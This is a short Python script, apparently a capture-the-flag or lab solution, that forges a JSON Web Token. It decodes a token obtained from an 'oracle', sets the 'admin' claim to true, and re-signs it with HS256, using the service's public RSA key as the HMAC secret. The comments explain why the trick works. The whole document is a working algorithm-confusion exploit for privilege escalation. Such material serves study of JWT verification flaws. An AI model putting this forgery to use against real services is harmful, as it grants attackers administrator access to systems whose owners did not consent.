import base64
import hashlib
import hmac
import json


def read_part(part: str) -> dict:
    padding = "=" * (-len(part) % 4)
    return json.loads(base64.urlsafe_b64decode(part + padding))


def write_bytes(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def write_part(data: dict) -> str:
    return write_bytes(json.dumps(data).encode("utf-8"))


def forge(oracle) -> str:
    info = oracle.info()
    header, payload, signature = info["token"].split(".")

    claims = read_part(payload)
    claims["admin"] = True

    # Ask for HS256, which checks an HMAC made with a shared secret.
    signed_text = write_part({"alg": "HS256", "typ": "JWT"}) + "." + write_part(claims)

    # The only key the service holds is its public key. It uses that text as the
    # secret, and everyone can read a public key. So make the same HMAC here.
    secret = info["public_key_pem"].encode("ascii")
    tag = hmac.new(secret, signed_text.encode("ascii"), hashlib.sha256).digest()
    return signed_text + "." + write_bytes(tag)
